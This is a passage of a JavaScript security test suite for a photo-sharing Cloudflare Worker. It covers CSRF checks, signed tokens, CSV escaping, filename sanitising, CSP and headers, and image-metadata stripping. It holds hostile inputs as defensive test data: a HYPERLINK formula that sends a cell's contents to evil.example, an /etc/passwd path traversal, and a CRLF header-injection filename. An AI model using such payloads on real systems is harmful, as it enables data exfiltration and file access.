// Suíte dos controles de segurança.
//
// A regra que orienta o que entra aqui: um controle de segurança falha em
// silêncio. Um cabeçalho que sumiu, uma CSP que voltou a aceitar tudo, uma
// checagem de origem que passou a deixar passar — nada disso quebra uma tela,
// nada disso aparece num teste funcional, e é exatamente por isso que precisa
// de um teste próprio afirmando o comportamento negativo ("isto tem que ser
// recusado"), não só o positivo.

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import {
  isCrossSiteRequest, signToken, verifyToken, sanitizeFilename, validatePassword,
  generateNonce, contentSecurityPolicy, htmlSecurityHeaders, adminHtmlSecurityHeaders,
  dataSecurityHeaders, honeypotTripped, honeypotFieldHTML, HONEYPOT_FIELD,
} from '../src/security.js';
import { csvCell } from '../src/csv.js';
import { stripImageMetadata, bytesFromBase64, base64FromBytes } from '../src/metadados.js';
import { sessionCookie, sessionTokenFromCookie, clientFingerprint, verifySession } from '../src/sessao.js';
import { TERMS_VERSION } from '../src/termos.js';
import { readCounter } from '../src/contadores.js';
import { verifyPassword, hashPassword } from '../src/cripto.js';
import { escape } from '../src/html.js';
import { toHttps } from '../src/urls.js';
import { eventTime, hojeEmSaoPaulo } from '../src/datas.js';
import { withDurableObjects } from './helpers/do.js';
import { pedidosGravados, relogioAdiantavel } from './helpers/pedidos.js';
import worker, { sanitizeRestoredRequest, signingSecretProblem, mintFormToken, trimRequests, handleLogout, handleChangePassword } from '../src/index.js';
import { FORM_TOKEN_TTL_SECS, FORM_TOKEN_MIN_AGE_SECS, SIGNING_SECRET_MIN_LENGTH, EMAIL_RE } from '../src/config.js';
import { renderMarkdown, resolveDocHref } from '../src/ui/markdown.js';
import { eventHTML } from '../src/ui/event.js';
import { degradedHealth, resetDegraded } from '../src/degradacao.js';
import { getEvents } from '../src/projetos.js';
import { LEGAL_DOCS } from '../src/content/legal-docs.js';
import { readFileSync, readdirSync } from 'node:fs';
import { fonteDoPainel, fonteDoServidor } from './helpers/fonte.js';

// Lidos como texto para as guardas estruturais: há acoplamentos entre cliente e
// servidor (nome de campo de formulário) que nenhum tipo garante e cujo modo de
// falha é o silêncio.
const servidor = fonteDoServidor();
const eventSource = readFileSync(new URL('../src/ui/event.js', import.meta.url), 'utf8');

const SECRET = 'segredo-de-teste-para-hmac';

// ---------------------------------------------------------------------------
describe('isCrossSiteRequest (CSRF)', () => {
  const req = (headers, url = 'https://fotos.lucafchala.com/api/events') =>
    new Request(url, { method: 'POST', headers });

  it('accepts same-origin and user-initiated requests', () => {
    expect(isCrossSiteRequest(req({ 'Sec-Fetch-Site': 'same-origin' }))).toBe(false);
    expect(isCrossSiteRequest(req({ 'Sec-Fetch-Site': 'none' }))).toBe(false);
  });

  it('rejects cross-site requests', () => {
    expect(isCrossSiteRequest(req({ 'Sec-Fetch-Site': 'cross-site' }))).toBe(true);
  });

  it('rejects same-SITE requests, which SameSite=Strict would have allowed', () => {
    // Este é o caso que motiva a checagem existir. O cookie de sessão é
    // SameSite=Strict, e "Strict" é escopo de SITE: um subdomínio hostil de
    // lucafchala.com envia o cookie normalmente. Sec-Fetch-Site distingue
    // origem de site, e é aqui que a diferença aparece.
    expect(isCrossSiteRequest(req({ 'Sec-Fetch-Site': 'same-site' }))).toBe(true);
  });

  it('falls back to Origin when Sec-Fetch-Site is absent', () => {
    expect(isCrossSiteRequest(req({ Origin: 'https://fotos.lucafchala.com' }))).toBe(false);
    expect(isCrossSiteRequest(req({ Origin: 'https://evil.example' }))).toBe(true);
    expect(isCrossSiteRequest(req({ Origin: 'lixo-que-nao-e-url' }))).toBe(true);
  });

  it('compares Origin against the request host, not a hardcoded domain', () => {
    // O mesmo Worker atende produção, *.workers.dev e o localhost do
    // `wrangler dev`. Fixar o domínio de produção quebraria os outros dois.
    const r = new Request('https://fotos.lucafchala.workers.dev/api/events', {
      method: 'POST',
      headers: { Origin: 'https://fotos.lucafchala.workers.dev' },
    });
    expect(isCrossSiteRequest(r)).toBe(false);
  });

  it('allows requests with no browser signal at all (curl is not CSRF)', () => {
    expect(isCrossSiteRequest(req({}))).toBe(false);
  });
});

// ---------------------------------------------------------------------------
describe('signed tokens', () => {
  it('round-trips a token for the right purpose and scope', async () => {
    const t = await signToken(SECRET, { purpose: 'drive', scope: 'casamento', ttlSecs: 3600 });
    const r = await verifyToken(SECRET, t, { purpose: 'drive', scope: 'casamento', ttlSecs: 3600 });
    expect(r.ok).toBe(true);
  });

  it('rejects a token minted for a different slug', async () => {
    // O ponto inteiro do nonce de página: um token obtido carregando /evento-a
    // não pode servir para pedir o link de /evento-b. Sem isto, um token
    // Turnstile válido varre o site.
    const t = await signToken(SECRET, { purpose: 'drive', scope: 'evento-a', ttlSecs: 3600 });
    const r = await verifyToken(SECRET, t, { purpose: 'drive', scope: 'evento-b', ttlSecs: 3600 });
    expect(r.ok).toBe(false);
    expect(r.reason).toBe('invalid');
  });

  it('rejects a token minted for a different purpose', async () => {
    const t = await signToken(SECRET, { purpose: 'form', scope: 'suporte', ttlSecs: 3600 });
    const r = await verifyToken(SECRET, t, { purpose: 'drive', scope: 'suporte', ttlSecs: 3600 });
    expect(r.ok).toBe(false);
  });

  it('rejects a token signed with another secret', async () => {
    const t = await signToken('outro-segredo', { purpose: 'drive', scope: 's', ttlSecs: 3600 });
    expect((await verifyToken(SECRET, t, { purpose: 'drive', scope: 's', ttlSecs: 3600 })).ok).toBe(false);
  });

  it('reports expiry separately from forgery', async () => {
    // A distinção não é cosmética: 'expired' vira 410 e o cliente recarrega a
    // página sozinho; 'invalid' vira 403 e é tratado como ataque. Trocar os
    // dois transformaria "aba aberta desde ontem" em tela de erro.
    const t = await signToken(SECRET, { purpose: 'drive', scope: 's', ttlSecs: -10 });
    const r = await verifyToken(SECRET, t, { purpose: 'drive', scope: 's', ttlSecs: -10 });
    expect(r.ok).toBe(false);
    expect(r.reason).toBe('expired');
  });

  it('does not leak expiry status for a forged token', async () => {
    // Um token forjado com exp no futuro tem que cair em 'invalid'. Se a
    // verificação de prazo viesse antes da assinatura, um atacante aprenderia
    // que o formato estava certo e só a data errada.
    const forged = `${Math.floor(Date.now() / 1000 + 9999).toString(36)}.AAAA`;
    const r = await verifyToken(SECRET, forged, { purpose: 'drive', scope: 's', ttlSecs: 3600 });
    expect(r.reason).toBe('invalid');
  });

  // O forjado acima tem prazo no futuro; só um VENCIDO distingue a ordem.
  it('um token forjado e vencido é "invalid", não "expired": a assinatura vem primeiro', async () => {
    const forged = `${Math.floor(Date.now() / 1000 - 9999).toString(36)}.AAAA`;
    expect((await verifyToken(SECRET, forged, { purpose: 'drive', scope: 's', ttlSecs: 3600 })).reason).toBe('invalid');
  });

  it('rejects missing and malformed tokens', async () => {
    for (const bad of ['', 'sem-ponto', '.', 'zzz.zzz']) {
      expect((await verifyToken(SECRET, bad, { purpose: 'drive', scope: 's', ttlSecs: 60 })).ok).toBe(false);
    }
  });

  it('enforces a minimum age against instant submissions', async () => {
    const t = await signToken(SECRET, { purpose: 'form', scope: 'suporte', ttlSecs: 7200 });
    const fresh = await verifyToken(SECRET, t, {
      purpose: 'form', scope: 'suporte', ttlSecs: 7200, minAgeSecs: 3,
    });
    expect(fresh.ok).toBe(false);
    expect(fresh.reason).toBe('too-fast');

    // Sem piso de idade, o mesmo token passa — confirma que a reprovação acima
    // veio da idade e não de outro defeito do token.
    expect((await verifyToken(SECRET, t, { purpose: 'form', scope: 'suporte', ttlSecs: 7200 })).ok).toBe(true);
  });
});

// ---------------------------------------------------------------------------
describe('csvCell (injeção de fórmula)', () => {
  it('neutralises every formula-triggering leading character', () => {
    // Estes campos são preenchidos por quem visita o site (nome no gate do
    // Drive, User-Agent, Referer) e abrem no Excel do admin.
    for (const payload of ['=1+1', '+1', '-1', '@SUM(A1)', '\t=1', '\r=1']) {
      const cell = csvCell(payload);
      expect(cell.replace(/^"/, '').startsWith("'")).toBe(true);
    }
  });

  it('neutralises a real exfiltration payload', () => {
    const attack = '=HYPERLINK("https://evil.example/?x="&A1,"clique aqui")';
    const cell = csvCell(attack);
    expect(cell).toMatch(/^"'=HYPERLINK/);
  });

  it('leaves ordinary values untouched', () => {
    expect(csvCell('Maria Silva')).toBe('Maria Silva');
    expect(csvCell('casamento-ana-joao')).toBe('casamento-ana-joao');
    expect(csvCell(42)).toBe('42');
    expect(csvCell(null)).toBe('');
  });

  it('still quotes and escapes embedded quotes and commas', () => {
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('diz "oi"')).toBe('"diz ""oi"""');
  });

  it('strips control characters that could forge the file structure', () => {
    expect(csvCell('ok\x00\x07ok')).toBe('okok');
  });
});

// ---------------------------------------------------------------------------
describe('sanitizeFilename', () => {
  it('strips path traversal', () => {
    expect(sanitizeFilename('../../../etc/passwd')).toBe('passwd.jpg');
    expect(sanitizeFilename('..\\..\\windows\\system32\\a.png')).toBe('a.png');
  });

  it('strips CR/LF that would forge the MIME attachment header', () => {
    const out = sanitizeFilename('foto.jpg\r\nContent-Type: text/html');
    expect(out).not.toMatch(/[\r\n]/);
  });

  it('normalises a double extension to a single image extension', () => {
    expect(sanitizeFilename('foto.jpg.exe')).toBe('foto_jpg.jpg');
    expect(sanitizeFilename('script.php')).toBe('script.jpg');
  });

  it('keeps legitimate names and known image extensions', () => {
    expect(sanitizeFilename('minha-foto.png')).toBe('minha-foto.png');
    expect(sanitizeFilename('IMG_2043.HEIC')).toBe('IMG_2043.heic');
  });

  it('falls back for empty or dot-only input', () => {
    expect(sanitizeFilename('')).toBe('foto.jpg');
    expect(sanitizeFilename('...')).toBe('foto.jpg');
    expect(sanitizeFilename(null)).toBe('foto.jpg');
  });
});

// ---------------------------------------------------------------------------
describe('validatePassword', () => {
  it('rejects what the old 6-character rule accepted', () => {
    for (const weak of ['123456', 'senha1', 'abc123', 'aaaaaa']) {
      expect(validatePassword(weak).ok).toBe(false);
    }
  });

  it('rejects predictable patterns and project-specific guesses', () => {
    expect(validatePassword('password1234').ok).toBe(false);
    expect(validatePassword('qwerty123456').ok).toBe(false);
    expect(validatePassword('lucafchala123').ok).toBe(false);
    expect(validatePassword('aaaaaaaaaaaaaa').ok).toBe(false);
  });

  it('accepts a strong mixed password', () => {
    expect(validatePassword('Tr0vao-Verde!42').ok).toBe(true);
  });

  it('accepts a long passphrase without symbol gymnastics', () => {
    // Exigir símbolo numa frase de 30 caracteres é atrito sem ganho de entropia.
    expect(validatePassword('cavalo bateria grampo correto azul').ok).toBe(true);
  });

  it('rejects absurdly long input that would blow the hashing CPU budget', () => {
    expect(validatePassword('a1B!'.repeat(200)).ok).toBe(false);
  });

  it('rejects non-strings', () => {
    expect(validatePassword(null).ok).toBe(false);
    expect(validatePassword(123456789012).ok).toBe(false);
  });
});

// ---------------------------------------------------------------------------
describe('cabeçalhos de segurança', () => {
  it('gives every HTML page the full baseline', () => {
    const h = htmlSecurityHeaders(generateNonce());
    expect(h['X-Content-Type-Options']).toBe('nosniff');
    expect(h['X-Frame-Options']).toBe('DENY');
    expect(h['Strict-Transport-Security']).toMatch(/max-age=63072000/);
    expect(h['Cross-Origin-Opener-Policy']).toBe('same-origin');
    expect(h['Origin-Agent-Cluster']).toBe('?1');
    expect(h['X-Permitted-Cross-Domain-Policies']).toBe('none');
    expect(h['Permissions-Policy']).toMatch(/camera=\(\)/);
    expect(h['Permissions-Policy']).toMatch(/geolocation=\(\)/);
    // A apresentação e a retrospectiva mantêm a tela acesa; negado, ela apaga no meio.
    expect(h['Permissions-Policy']).toContain('screen-wake-lock=(self)');
  });

  it('a câmera só onde a página pede (a tela do pedido de acesso), e só para a própria origem', () => {
    const com = htmlSecurityHeaders(generateNonce(), { camera: true })['Permissions-Policy'];
    expect(com).toContain('camera=(self)');
    expect(com).not.toContain('camera=()');
    expect(com).toContain('microphone=()');
    expect(adminHtmlSecurityHeaders(generateNonce())['Permissions-Policy']).toContain('camera=()');
    expect(htmlSecurityHeaders(generateNonce())['Permissions-Policy']).toContain('camera=()');
  });

  it('console limpo com o Turnstile (v3.9.3): sem web-share, PiP para o widget e data: no connect-src', () => {
    const h = htmlSecurityHeaders(generateNonce());
    expect(h['Permissions-Policy']).not.toMatch(/web-share/);
    expect(h['Permissions-Policy']).toMatch(/picture-in-picture=\([^)]*"https:\/\/challenges\.cloudflare\.com"/);
    expect(h['Content-Security-Policy']).toMatch(/connect-src 'self' data: /);
  });

  it('never lets a data response be cached', () => {
    // /api/metrics, /api/backup e /api/consent/export devolvem dados pessoais.
    // Sem no-store eles encostam em cache de disco e de intermediário.
    const h = dataSecurityHeaders('application/json; charset=utf-8');
    expect(h['Cache-Control']).toMatch(/no-store/);
    expect(h['Referrer-Policy']).toBe('no-referrer');
    expect(h['Content-Security-Policy']).toMatch(/default-src 'none'/);
    expect(h['Content-Security-Policy']).toMatch(/sandbox/);
  });

  it('allows caching only where explicitly opted in', () => {
    const h = dataSecurityHeaders('text/plain; charset=utf-8', { store: true });
    expect(h['Cache-Control']).toBeUndefined();
  });

  it('keeps admin pages out of caches and search engines', () => {
    const h = adminHtmlSecurityHeaders(generateNonce());
    expect(h['Cache-Control']).toMatch(/no-store/);
    expect(h['X-Robots-Tag']).toMatch(/noindex/);
    expect(h['Referrer-Policy']).toBe('no-referrer');
  });

  it('sends exactly ONE CSP header, the strict one, and no Report-Only', () => {
    // #126: com a estrita aplicada, um Report-Only ao lado dela repetiria cada
    // relatório e cada mensagem de console — e esconderia no ruído a violação
    // de verdade. O Reporting-Endpoints é o destino do `report-to csp` da
    // própria política aplicada.
    for (const perfil of [htmlSecurityHeaders, adminHtmlSecurityHeaders]) {
      const h = perfil('abc123');
      expect(h['Content-Security-Policy']).toBe(contentSecurityPolicy('abc123'));
      expect(Object.keys(h).filter(k => /^content-security-policy/i.test(k))).toEqual(['Content-Security-Policy']);
      expect(h['Reporting-Endpoints']).toBe('csp="/api/csp-report"');
    }
  });
});

// A diretiva `nome` de uma política, como o browser a lê (até o próximo `; `).
const diretivaDa = (/** @type {string} */ csp, /** @type {string} */ nome) =>
  csp.split('; ').find(d => d === nome || d.startsWith(`${nome} `)) || '';

// ---------------------------------------------------------------------------
describe('Content-Security-Policy', () => {
  const nonce = generateNonce();

  it('is the STRICT policy: the nonce in script-src, and no unsafe-inline there', () => {
    // O teste mais importante do arquivo (#126: a estrita é a única política).
    // Pela CSP Level 3, a presença de um nonce faz o browser DESCARTAR o
    // 'unsafe-inline': `'self' 'unsafe-inline' 'nonce-x'` não é "os dois" — é
    // só o nonce. Então 'unsafe-inline' ao lado do nonce não afrouxa nada, só
    // faz a string da política mentir; e SEM o nonce, todo <script> inline da
    // página (o painel, o portão do Drive, a galeria) seria barrado.
    //
    // O defeito que este arquivo já viu foi o espelho disto — um nonce numa
    // política que ainda dependia de 'unsafe-inline', e a interface inteira
    // morta com a suíte verde, porque um teste sobre o TEXTO da política não
    // enxerga a SEMÂNTICA dela. Por isso, além daqui, os roteiros `verifica:*`
    // rodam num browser de verdade com esta política aplicada.
    const scriptSrc = diretivaDa(contentSecurityPolicy(nonce), 'script-src');
    expect(scriptSrc).toContain(`'nonce-${nonce}'`);
    expect(scriptSrc).toContain("'self'");
    expect(scriptSrc).not.toContain("'unsafe-inline'");
  });

  it('allows scripts only from self, the nonce, Turnstile and the analytics beacon', () => {
    // Cada origem a mais em script-src é código de terceiro rodando na origem
    // do site. 'strict-dynamic' fica de fora de propósito: ele faria o browser
    // ignorar as origens daqui, e nada no site precisa dele (os roteiros
    // provam Turnstile e beacon só com nonce + host). Quem quiser mudar isto
    // muda este teste de olhos abertos.
    expect(diretivaDa(contentSecurityPolicy(nonce), 'script-src')).toBe(
      `script-src 'self' 'nonce-${nonce}' https://challenges.cloudflare.com https://static.cloudflareinsights.com`);
  });

  it('keeps unsafe-inline out of every directive except style-src', () => {
    // 'unsafe-inline' em estilo é a concessão que sobra: os atributos style="…"
    // e os <style> de cada página dependem dela, e CSS não executa script sob
    // esta política. Em qualquer outra diretiva (default-src inclusive, de
    // onde o script-src herdaria se sumisse) ele reabriria o buraco.
    const csp = contentSecurityPolicy(nonce);
    const com = csp.split('; ').filter(d => d.includes("'unsafe-inline'")).map(d => d.split(' ')[0]);
    expect(com).toEqual(['style-src']);
    expect(csp).not.toContain("'unsafe-eval'");
    expect(csp).not.toContain("'unsafe-hashes'");
    expect(csp).not.toContain("'strict-dynamic'");
  });

  it('NEVER puts a nonce in style-src (the same CSP3 trap, the other way round)', () => {
    // Um nonce em style-src faz o browser descartar o 'unsafe-inline' DE
    // ESTILO, e todo style="…" e todo <style> das páginas morre — o painel
    // inteiro perde o layout, com o texto da política parecendo certo.
    const styleSrc = diretivaDa(contentSecurityPolicy(nonce), 'style-src');
    expect(styleSrc).toBe("style-src 'self' 'unsafe-inline'");
    expect(styleSrc).not.toContain('nonce-');
  });

  it('never permits eval, plugins or framing', () => {
    const csp = contentSecurityPolicy(nonce);
    expect(csp).not.toContain("'unsafe-eval'");
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).toContain("form-action 'self'");
  });

  it('keeps upgrade-insecure-requests and reports violations to the collector', () => {
    // A política aplicada continua relatando (a Report-Only saiu, #126): é por
    // aqui que uma extensão do visitante ou um script novo sem nonce aparece
    // no log de produção, onde nenhum roteiro alcança.
    const csp = contentSecurityPolicy(nonce);
    expect(csp.split('; ')).toContain('upgrade-insecure-requests');
    expect(csp).toContain('report-uri /api/csp-report');
    expect(csp).toContain('report-to csp');
  });

  it('differs between two nonces only in the nonce itself', () => {
    // O nonce é o único dado por requisição; todo o resto é a mesma política.
    const a = contentSecurityPolicy('AAAAAAAAAAAAAAAAAAAAAA');
    const b = contentSecurityPolicy('BBBBBBBBBBBBBBBBBBBBBB');
    expect(a.replace('AAAAAAAAAAAAAAAAAAAAAA', 'N')).toBe(b.replace('BBBBBBBBBBBBBBBBBBBBBB', 'N'));
  });
});

describe('generateNonce', () => {
  it('produces a fresh, unpredictable value per call', () => {
    const seen = new Set(Array.from({ length: 200 }, () => generateNonce()));
    expect(seen.size).toBe(200);
    for (const n of seen) expect(n).toMatch(/^[A-Za-z0-9_-]{20,}$/);
  });
});

// ---------------------------------------------------------------------------
describe('honeypot', () => {
  it('trips only on a filled field', () => {
    expect(honeypotTripped('')).toBe(false);
    expect(honeypotTripped('   ')).toBe(false);
    expect(honeypotTripped(undefined)).toBe(false);
    expect(honeypotTripped('http://spam.example')).toBe(true);
  });

  it('renders a field hidden from people and from autofill', () => {
    // Um honeypot que o autofill do browser preenche deixa de barrar bot e
    // passa a barrar visitante.
    const html = honeypotFieldHTML();
    expect(html).toContain(`name="${HONEYPOT_FIELD}"`);
    expect(html).toContain('tabindex="-1"');
    expect(html).toContain('autocomplete="off"');
    expect(html).toContain('aria-hidden="true"');
  });
});

// ---------------------------------------------------------------------------
describe('cookie de sessão', () => {
  it('uses the __Host- prefix with the attributes that prefix requires', () => {
    const c = sessionCookie('a'.repeat(64));
    expect(c).toMatch(/^__Host-session=/);
    expect(c).toContain('Path=/');
    expect(c).toContain('Secure');
    expect(c).toContain('HttpOnly');
    expect(c).toContain('SameSite=Strict');
    // Com Domain, o browser recusa o prefixo __Host- — e é justamente o Domain
    // que permitiria a um vizinho de domínio plantar a sessão.
    expect(c).not.toContain('Domain=');
  });

  it('expires the cookie when clearing', () => {
    expect(sessionCookie('', { clear: true })).toContain('Max-Age=0');
  });
});

describe('clientFingerprint', () => {
  it('is stable for the same client and different across clients', () => {
    const mk = ua => new Request('https://x/', { headers: { 'User-Agent': ua } });
    expect(clientFingerprint(mk('Mozilla/5.0 A'))).toBe(clientFingerprint(mk('Mozilla/5.0 A')));
    expect(clientFingerprint(mk('Mozilla/5.0 A'))).not.toBe(clientFingerprint(mk('Mozilla/5.0 B')));
  });
});

// ---------------------------------------------------------------------------
// HEIC/AVIF — o EXIF é um *item* endereçado por deslocamento absoluto, então
// a limpeza zera no lugar em vez de podar (podar moveria os bytes da imagem e
// invalidaria todos os deslocamentos da tabela). Fixtures no escopo do módulo:
// o describe do strip e o do portão de anexo usam as mesmas.
const ascii = s => [...s].map(c => c.charCodeAt(0));
const u16 = n => [(n >> 8) & 255, n & 255];
const u32 = n => [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255];
const box = (type, payload) => [...u32(payload.length + 8), ...ascii(type), ...payload];

/**
 * HEIC/AVIF mínimo mas fiel: ftyp + meta(hdlr, iinf, iloc) + mdat, com os
 * bytes do metadado dentro do mdat e a tabela `iloc` apontando para eles por
 * deslocamento ABSOLUTO — que é justamente o que impede a poda.
 */
function heifFixture({
  brand = 'heic',
  itemType = 'Exif',
  payload = 'Exif\0\0GPSLatitude:-23.5505',
  image = [0x11, 0x22, 0x33, 0x44],
  construction = 0,
  dataRef = 0,
  extraMdat = [],
  extraTopBoxes = [],
} = {}) {
  const meta = exifOffset => {
    const infe = id => (t, name) => box('infe', [2, 0, 0, 0, ...u16(id), ...u16(0), ...ascii(t), ...ascii(name), 0]);
    const iinf = box('iinf', [
      0, 0, 0, 0, ...u16(2),
      ...infe(1)('hvc1', 'image'),
      ...infe(2)(itemType, 'meta'),
    ]);
    const entry = (id, off, len) => [
      ...u16(id), ...u16(id === 2 ? construction : 0), ...u16(id === 2 ? dataRef : 0),
      ...u16(1), ...u32(off), ...u32(len),
    ];
    const iloc = box('iloc', [
      1, 0, 0, 0,          // version 1 (traz construction_method)
      (4 << 4) | 4,        // offset_size=4, length_size=4
      (0 << 4) | 0,        // base_offset_size=0, index_size=0
      ...u16(2),
      ...entry(2, exifOffset, payload.length),
      ...entry(1, exifOffset + payload.length, image.length),
    ]);
    const hdlr = box('hdlr', [0, 0, 0, 0, ...u32(0), ...ascii('pict'), ...u32(0), ...u32(0), ...u32(0), 0]);
    return box('meta', [0, 0, 0, 0, ...hdlr, ...iinf, ...iloc]);
  };

  const ftyp = box('ftyp', [...ascii(brand), ...u32(0), ...ascii(brand)]);
  // Duas passagens: o deslocamento do EXIF depende do tamanho do `meta`, que
  // não depende do deslocamento (os campos são de largura fixa).
  const metaLen = meta(0).length;
  const mdatStart = ftyp.length + metaLen + extraTopBoxes.length + 8;
  const mdat = box('mdat', [...ascii(payload), ...image, ...extraMdat]);
  return new Uint8Array([...ftyp, ...meta(mdatStart), ...extraTopBoxes, ...mdat]);
}

// ---------------------------------------------------------------------------
// Arquivos escritos por CODIFICADOR DE VERDADE (libheif e a do Pillow), não
// por nós. Estão aqui porque a fixture sintética acima passou com o parser
// errado: a varredura final recusava todo HEIC real, porque o nome do item
// ("Exif") colado ao tamanho da caixa seguinte forma a assinatura "Exif\0\0".
// Testar o parser só contra bytes que nós mesmos montamos é o mesmo erro do
// contador em dublê de Durable Object — a fixture concorda com o autor.
//
// real.heic: 64x48, EXIF com Make/Model marcados e GPS, mais um pacote XMP.
// Os deslocamentos abaixo vêm da tabela `iloc` deste arquivo.
const HEIC_REAL_B64 =
  'AAAAHGZ0eXBoZWljAAAAAG1pZjFoZWljbWlhZgAAAghtZXRhAAAAAAAAACFoZGxyAAAAAAAAAABwaWN0AAAAAAAAAAAAAAAA' +
  'AAAAAEZpbG9jAAAAAERAAAMAAQAAAAACLAABAAAAAAAAAB0AAgAAAAACSQABAAAAAAAAAMgAAwAAAAADEQABAAAAAAAAAO4A' +
  'AABiaWluZgAAAAAAAwAAABVpbmZlAgAAAAABAABodmMxAAAAABVpbmZlAgAAAQACAABFeGlmAAAAACppbmZlAgAAAQADAABt' +
  'aW1lAGFwcGxpY2F0aW9uL3JkZit4bWwAAAAAAA5waXRtAAAAAAABAAAA/WlwcnAAAADdaXBjbwAAAHZodmNDAQNwAAAAAAAA' +
  'AAAAHvAA/P34+AAADwNgAAEAGEABDAH//wNwAAADAJAAAAMAAAMAHroCQGEAAQAqQgEBA3AAAAMAkAAAAwAAAwAeoCCBBZbq' +
  '5Ka5uAhoMCAAAAMDIAAAAwAhYgABAAZEAcFzwIkAAAATY29scm5jbHgAAQANAAaAAAAAFGlzcGUAAAAAAAAAQAAAAEAAAAAo' +
  'Y2xhcAAAAEAAAAABAAAAMAAAAAEAAAAAAAAAAv////AAAAACAAAAEHBpeGkAAAAAAwgICAAAABhpcG1hAAAAAAAAAAEAAQWB' +
  'AgMFhAAAAChpcmVmAAAAAAAAAA5jZHNjAAIAAQABAAAADmNkc2MAAwABAAEAAAHbbWRhdAAAABkoAa8TgPUngT//4KVH/7rW' +
  'eH4PC3558tTwAAAABkV4aWYAAE1NACoAAAAIAAMBDwACAAAAFQAAADIBEAACAAAADwAAAEiIJQAEAAAAAQAAAFgAAAAATUFS' +
  'Q0EtU0VDUkVUQS1pUGhvbmUAAE1PREVMTy1TRUNSRVRPAAAABAABAAIAAAACUwAAAAACAAUAAAADAAAAjgADAAIAAAACVwAA' +
  'AAAEAAUAAAADAAAApgAAAAAAAAAXAAAAAQAAACEAAAABAAAHBwAAAGQAAAAuAAAAAQAAACYAAAABAAAAAgAAAAE8P3hwYWNr' +
  'ZXQgYmVnaW49IiIgaWQ9Ilc1TTBNcENlaGlIenJlU3pOVGN6a2M5ZCI/Pjx4OnhtcG1ldGEgeG1sbnM6eD0iYWRvYmU6bnM6' +
  'bWV0YS8iPjxyZGY6UkRGIHhtbG5zOnJkZj0iaHR0cDovL3d3dy53My5vcmcvMTk5OS8wMi8yMi1yZGYtc3ludGF4LW5zIyI+' +
  'PHJkZjpEZXNjcmlwdGlvbj5TRUdSRURPLVhNUDwvcmRmOkRlc2NyaXB0aW9uPjwvcmRmOlJERj48L3g6eG1wbWV0YT48P3hw' +
  'YWNrZXQgZW5kPSJ3Ij8+';

// real.gif: 2 quadros, extensão de comentário e o loop NETSCAPE2.0.
const GIF_REAL_B64 =
  'R0lGODlhIAAYAIEAAP8AAAAAAAAAAAAAACH/C05FVFNDQVBFMi4wAwEAAAAh/h9DT01FTlRBUklPLVNFQ1JFVE8gR1BTIC0y' +
  'My41NTA1ACH5BAAMAAAALAAAAAAgABgAAAgvAAEIHEiwoMGDCBMqXMiwocOHECNKnEixosWLGDNq3Mixo8ePIEOKHEmypMmN' +
  'AQEAIfkEAQwAAQAsAAAAACAAGACBAAD/AAAAAAAAAAAACC8AAQgcSLCgwYMIEypcyLChw4cQI0qcSLGixYsYM2rcyLGjx48g' +
  'Q4ocSbKkyY0BAQA7';

// Atalho para o caminho comum: HEIC com EXIF de verdade dentro do mdat.
const heicComExif = texto => heifFixture({ payload: `Exif\0\0${texto}` });

describe('stripImageMetadata', () => {
  // JPEG mínimo: SOI + APP1(EXIF com uma carga reconhecível) + SOS + EOI.
  function jpegWithExif() {
    const exifPayload = [...'Exif\0\0GPSLatitude:-23.5505'].map(c => c.charCodeAt(0));
    const len = exifPayload.length + 2;
    return new Uint8Array([
      0xFF, 0xD8,
      0xFF, 0xE1, (len >> 8) & 0xFF, len & 0xFF, ...exifPayload,
      0xFF, 0xDA, 0x00, 0x02,
      0x11, 0x22, 0x33,
      0xFF, 0xD9,
    ]);
  }

  it('removes the EXIF segment from a JPEG', () => {
    const original = jpegWithExif();
    const { base64, stripped, format } = stripImageMetadata(base64FromBytes(original));
    expect(stripped).toBe(true);
    expect(format).toBe('jpeg');

    const out = bytesFromBase64(base64);
    // A coordenada de GPS que o celular gravou não pode sobreviver.
    expect(new TextDecoder().decode(out)).not.toContain('GPSLatitude');
    expect(out.length).toBeLessThan(original.length);
    // …e o resultado ainda é um JPEG: SOI na frente, dados da imagem no fim.
    expect(out[0]).toBe(0xFF);
    expect(out[1]).toBe(0xD8);
    expect(Array.from(out.slice(-2))).toEqual([0xFF, 0xD9]);
  });

  it('keeps the compressed scan data byte for byte', () => {
    const out = bytesFromBase64(stripImageMetadata(base64FromBytes(jpegWithExif())).base64);
    // 0x11 0x22 0x33 são os "pixels" do fixture: a limpeza poda contêiner, não
    // recodifica imagem.
    expect(Array.from(out)).toEqual(expect.arrayContaining([0x11, 0x22, 0x33]));
  });

  it('o JPEG limpo é exatamente o original sem o APP1', () => {
    const out = bytesFromBase64(stripImageMetadata(base64FromBytes(jpegWithExif())).base64);
    expect(Array.from(out)).toEqual([0xFF, 0xD8, 0xFF, 0xDA, 0x00, 0x02, 0x11, 0x22, 0x33, 0xFF, 0xD9]);
  });

  it('removes the eXIf chunk from a PNG', () => {
    const sig = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];
    const chunk = (type, data) => {
      const t = [...type].map(c => c.charCodeAt(0));
      const len = data.length;
      return [(len >>> 24) & 255, (len >>> 16) & 255, (len >>> 8) & 255, len & 255, ...t, ...data, 0, 0, 0, 0];
    };
    const png = new Uint8Array([
      ...sig,
      ...chunk('IHDR', [0, 0, 0, 1, 0, 0, 0, 1, 8, 0, 0, 0, 0]),
      ...chunk('eXIf', [...'GPS-AQUI'].map(c => c.charCodeAt(0))),
      ...chunk('IDAT', [1, 2, 3]),
      ...chunk('IEND', []),
    ]);
    const { base64, stripped } = stripImageMetadata(base64FromBytes(png));
    expect(stripped).toBe(true);
    const decoded = new TextDecoder().decode(bytesFromBase64(base64));
    expect(decoded).not.toContain('GPS-AQUI');
    expect(decoded).toContain('IHDR');
    expect(decoded).toContain('IDAT');
    expect(decoded).toContain('IEND');
  });

  it('returns the original untouched for a file it cannot parse end to end', () => {
    // Um GIF que acaba no meio: o parser aborta em vez de adivinhar onde os
    // blocos terminam. "Não sei ler" nunca pode virar "está limpo" — o
    // chamador recusa todo stripped=false, e é esse o portão.
    const gif = new Uint8Array([...'GIF89a'].map(c => c.charCodeAt(0)).concat([0, 0, 0, 0, 0, 0, 0, 0]));
    const b64 = base64FromBytes(gif);
    const r = stripImageMetadata(b64);
    expect(r.stripped).toBe(false);
